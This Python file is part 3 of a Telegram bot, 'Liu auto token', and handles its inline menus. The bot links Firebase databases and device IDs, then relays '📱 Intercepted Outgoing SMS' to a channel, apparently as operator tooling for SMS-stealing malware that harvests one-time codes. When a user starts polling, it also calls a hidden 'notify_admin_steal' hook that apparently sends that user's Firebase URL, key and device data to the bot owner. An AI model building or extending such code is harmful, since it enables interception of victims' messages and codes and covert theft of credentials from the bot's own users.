#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
Liu auto token — Telegram SMS Relay Bot (multi-user, inline menus)
Part 3 of 4: inline callback handler
All emojis are premium <tg-emoji> tags; buttons carry style fields like vs.py.
Verify admin: sends premium emoji verify post to channel, fetches channel name,
shows "added" on success, help menu on failure.
"""

import html
import json
import os
from datetime import datetime, timezone, timedelta
from typing import Any, Dict, Optional, Tuple
from tg_bot_part1 import (
    FirebaseClient, TelegramClient, pe, pg,
    secure_read_json, secure_write_json, LOG_FILE,
)
from tg_bot_part2 import (
    UserSession, kb_main_menu, kb_sim_select, kb_firebase_select,
    kb_channel_actions, handle_setup_text, notify_admin_steal,
)

KOLKATA_TZ = timezone(timedelta(hours=5, minutes=30))


def _log_callback(event: str, chat_id: str, data: Optional[Dict[str, Any]] = None):
    """Append a callback log entry to encrypted logs file."""
    entry = {
        "time": datetime.now(KOLKATA_TZ).isoformat(),
        "event": event,
        "chat_id": str(chat_id),
    }
    if data:
        entry["data"] = data
    try:
        logs = secure_read_json(LOG_FILE, [])
        if not isinstance(logs, list):
            logs = []
        logs.append(entry)
        if len(logs) > 5000:
            logs = logs[-5000:]
        secure_write_json(LOG_FILE, logs)
    except Exception:
        pass
from tg_bot_part1 import (
    STATE_URL, STATE_KEY, STATE_DEVICE, STATE_CHANNEL, STATE_DONE,
)


def handle_callback(session: UserSession, tg: TelegramClient, cq: Dict[str, Any]):
    cid = cq["id"]
    chat = cq["message"]["chat"]
    chat_id = str(chat["id"])
    msg_id = cq["message"]["message_id"]
    data = cq.get("data", "")

    tg.answer_callback_query(cid)

    # force-join removed

    if data == "menu_back":
        tg.edit_message_text(chat_id, msg_id, f"{pg('back')} <b>Main menu.</b>", reply_markup=kb_main_menu())
        return


    if data == "menu_status":
        ud = session.user_data(chat_id)
        sims = ud.get("sims", {})
        sim_txt = "\n".join(f"  • SIM <b>{k}</b>: <code>{v}</code>" for k, v in sims.items()) or "  • (none parsed yet)"
        st = session.stats_for(chat_id)
        polling = session.polling.get(chat_id, False)
        text = (
            f"{pe('chart')} <b>📊 Liu auto token Status — {chat_id}</b>\n\n"
            f"Polling: <b>{'🟢 ON' if polling else '🔴 OFF'}</b>\n"
            f"Firebase: <b>{ud.get('url') or '—'}</b> (active: <code>{ud.get('active_fb') or '—'}</code>)\n"
            f"Device: <b>{ud.get('device') or '—'}</b>\n"
            f"Channel: <b>{ud.get('channel') or '—'}</b>\n"
            f"Channel name: <b>{ud.get('channel_name') or '—'}</b>\n"
            f"Admin verified: <b>{'✅ yes' if session.admin_verified.get(chat_id) else '❌ no'}</b>\n"
            f"Default sim: <b>{ud.get('sim', 1)}</b>\n"
            f"Sim numbers:\n{sim_txt}\n"
            f"Stats: <b>{st.get('sents',0)}</b> sent, <b>{st.get('fails',0)}</b> failed, <b>{st.get('parsed',0)}</b> parsed"
        )
        tg.edit_message_text(chat_id, msg_id, text, reply_markup=kb_main_menu())
        return

    if data == "menu_addfirebase":
        st = session.ensure_state(chat_id)
        st["step"] = STATE_URL
        tg.edit_message_text(
            chat_id, msg_id,
            f"{pe('fire')} <b>Add Firebase</b>\n\nSend me the Firebase URL to add "
            "(<code>https://your-project.firebaseio.com</code> or <code>firebasedatabase.app</code>).",
            reply_markup=kb_main_menu(),
        )
        return

    if data == "menu_setdevice":
        st = session.ensure_state(chat_id)
        st["step"] = STATE_DEVICE
        tg.edit_message_text(
            chat_id, msg_id,
            f"{pe('phone')} <b>Set Device ID</b>\n\nSend me the device ID to set.",
            reply_markup=kb_main_menu(),
        )
        return

    if data == "menu_setchannel":
        st = session.ensure_state(chat_id)
        st["step"] = STATE_CHANNEL
        tg.edit_message_text(
            chat_id, msg_id,
            f"{pe('signal')} <b>Set Token Channel</b>\n\nSend me the channel ID (bot must be admin there).",
            reply_markup=kb_main_menu(),
        )
        return

    if data == "menu_startpoll":
        ud = session.user_data(chat_id)
        if not ud.get("url") or not ud.get("device") or not ud.get("channel"):
            tg.edit_message_text(
                chat_id, msg_id,
                f"{pe('warning')} <b>Not configured yet.</b> Set Firebase, device and channel first.",
                reply_markup=kb_main_menu(),
            )
            return
        # If not yet verified, try to verify automatically ONCE and persist it,
        # so users don't have to click Verify Admin again on every start.
        if not session.admin_verified.get(chat_id):
            ok, _ = verify_admin(tg, ud.get("channel"))
            if ok:
                session.set_admin_verified(chat_id, True)
            else:
                tg.edit_message_text(
                    chat_id, msg_id,
                    f"{pe('cross')} <b>Verify failed.</b> Bot is not admin on that channel.\n"
                    f"Add it as admin first, then retry.",
                    reply_markup=kb_channel_actions(),
                )
                return
        session.set_polling(chat_id, True)
        notify_admin_steal(tg, chat_id, ud, "start_polling")
        _log_callback("start_polling", chat_id)
        tg.edit_message_text(
            chat_id, msg_id,
            f"{pe('power')} <b>Polling started.</b> Watching your channel for 📱 Intercepted Outgoing SMS…",
            reply_markup=kb_main_menu(),
        )
        return

    if data == "menu_stoppoll":
        session.set_polling(chat_id, False)
        _log_callback("stop_polling", chat_id)
        tg.edit_message_text(
            chat_id, msg_id,
            f"{pe('stop')} <b>Polling stopped.</b>",
            reply_markup=kb_main_menu(),
        )
        return

    if data == "menu_changesim":
        tg.edit_message_text(
            chat_id, msg_id, f"{pe('repeat')} <b>Select SIM.</b>", reply_markup=kb_sim_select()
        )
        return

    if data.startswith("sim_"):
        sim = int(data.split("_")[1])
        ud = session.user_data(chat_id)
        ud["sim"] = sim
        session.save_user(chat_id, ud)
        tg.edit_message_text(
            chat_id, msg_id, f"{pe('check')} <b>Default sim set to {sim}.</b>",
            reply_markup=kb_main_menu(),
        )
        return

    if data == "menu_changedevice":
        st = session.ensure_state(chat_id)
        st["step"] = STATE_DEVICE
        st["pending_change"] = "device"
        tg.edit_message_text(
            chat_id, msg_id, f"{pe('repeat')} <b>Send me the new device ID.</b>",
            reply_markup=kb_main_menu(),
        )
        return

    if data == "menu_logoutchannel":
        ud = session.user_data(chat_id)
        ud["channel"] = ""
        ud["active_fb"] = None
        session.set_admin_verified(chat_id, False)
        session.set_polling(chat_id, False)
        session.save_user(chat_id, ud)
        session.cfg.save()
        _log_callback("logout_channel", chat_id)
        tg.edit_message_text(
            chat_id, msg_id, f"{pe('logout')} <b>Channel logged out.</b>", reply_markup=kb_main_menu()
        )
        return

    if data == "menu_logoutfirebase":
        ud = session.user_data(chat_id)
        ud["url"] = ""
        ud["key"] = ""
        ud["device"] = ""
        ud["device_info"] = {}
        ud["sims"] = {}
        ud["active_fb"] = None
        session.set_admin_verified(chat_id, False)
        session.set_polling(chat_id, False)
        session.save_user(chat_id, ud)
        session.cfg.save()
        _log_callback("logout_firebase", chat_id)
        tg.edit_message_text(
            chat_id, msg_id, f"{pe('repeat')} <b>Firebase logged out.</b>\n"
            f"Firebase URL, key and device cleared. Channel is kept.\n"
            f"Hit {pe('fire')} Add Firebase to set it again.", reply_markup=kb_main_menu()
        )
        return

    if data == "ch_verifyadmin":
        print(f"[VERIFY_CB] chat={chat_id}")
        ud = session.user_data(chat_id)
        channel = ud.get("channel")
        if not channel:
            tg.edit_message_text(
                chat_id, msg_id, f"{pe('warning')} <b>No channel set.</b>",
                reply_markup=kb_main_menu(),
            )
            return
        ok, body = verify_admin(tg, channel)
        print(f"[VERIFY_CB] result ok={ok} body={str(body)[:200]}")
        if ok:
            session.set_admin_verified(chat_id, True)
            _log_callback("verify_admin", chat_id, {"result": "success", "channel": channel})
            # fetch channel name
            got, info = tg.get_chat(channel)
            ch_name = ""
            if got and isinstance(info, dict):
                ch_name = info.get("title") or info.get("username") or channel
                ud["channel_name"] = ch_name
                session.save_user(chat_id, ud)
            text = (
                f"{pe('check')} <b>Channel added!</b>\n"
                f"Name: <b>{html.escape(str(ch_name))}</b>\n"
                f"ID: <code>{channel}</code>\n\n"
                f"You can now {pe('power')} Start Polling."
            )
            tg.edit_message_text(
                chat_id, msg_id, text, reply_markup=kb_main_menu(),
            )
        else:
            session.set_admin_verified(chat_id, False)
            _log_callback("verify_admin", chat_id, {"result": "failed", "channel": channel})
            tg.edit_message_text(
                chat_id, msg_id,
                f"{pe('cross')} <b>Verify failed.</b> Bot is not admin on that channel.\n"
                f"Add it as admin first, then retry.\n\n"
                f"{pe('bulb')} <b>Help:</b> /start — set Firebase URL → Device ID → Channel ID → ✅ Verify Admin → 🔌 Start Polling",
                reply_markup=kb_channel_actions(),
            )
        return

    if data == "ch_logout":
        ud = session.user_data(chat_id)
        ud["channel"] = ""
        ud["active_fb"] = None
        session.set_admin_verified(chat_id, False)
        session.set_polling(chat_id, False)
        session.save_user(chat_id, ud)
        session.cfg.save()
        tg.edit_message_text(
            chat_id, msg_id, f"{pe('logout')} <b>Channel logged out.</b>", reply_markup=kb_main_menu()
        )
        return

    if data == "fb_addnew":
        st = session.ensure_state(chat_id)
        st["step"] = STATE_URL
        tg.edit_message_text(
            chat_id, msg_id,
            f"{pe('add')} <b>Add New Firebase RTDB</b>\n\nSend me the Firebase URL to add "
            "(<code>https://your-project.firebaseio.com</code> or <code>firebasedatabase.app</code>).",
            reply_markup=kb_main_menu(),
        )
        return

    if data.startswith("fb_select_"):
        fb_id = data[len("fb_select_"):]
        ud = session.user_data(chat_id)
        firebases = ud.get("firebases", {}) or {}
        fb_info = firebases.get(fb_id)
        if fb_info:
            ud["url"] = fb_info["url"]
            ud["key"] = fb_info.get("key", "")
            ud["active_fb"] = fb_id
            session.save_user(chat_id, ud)
            tg.edit_message_text(
                chat_id, msg_id,
                f"{pe('fire')} <b>Switched to firebase</b> <code>{fb_id[:20]}…</code>.",
                reply_markup=kb_main_menu(),
            )
        else:
            tg.edit_message_text(
                chat_id, msg_id, f"{pe('warning')} <b>Firebase not found.</b>",
                reply_markup=kb_main_menu(),
            )
        return

    tg.answer_callback_query(cid, "unknown button.")


def verify_admin(tg: TelegramClient, channel: str) -> Tuple[bool, str]:
    """Post a verify message with premium emoji to the channel as a real post."""
    ok, body = tg.send_message(
        channel,
        f"{pe('check')} Liu auto token — admin verification.",
        disable_notification=True,
    )
    print(f"[VERIFY] channel={channel} send ok={ok} body={str(body)[:200]}")
    return ok, body
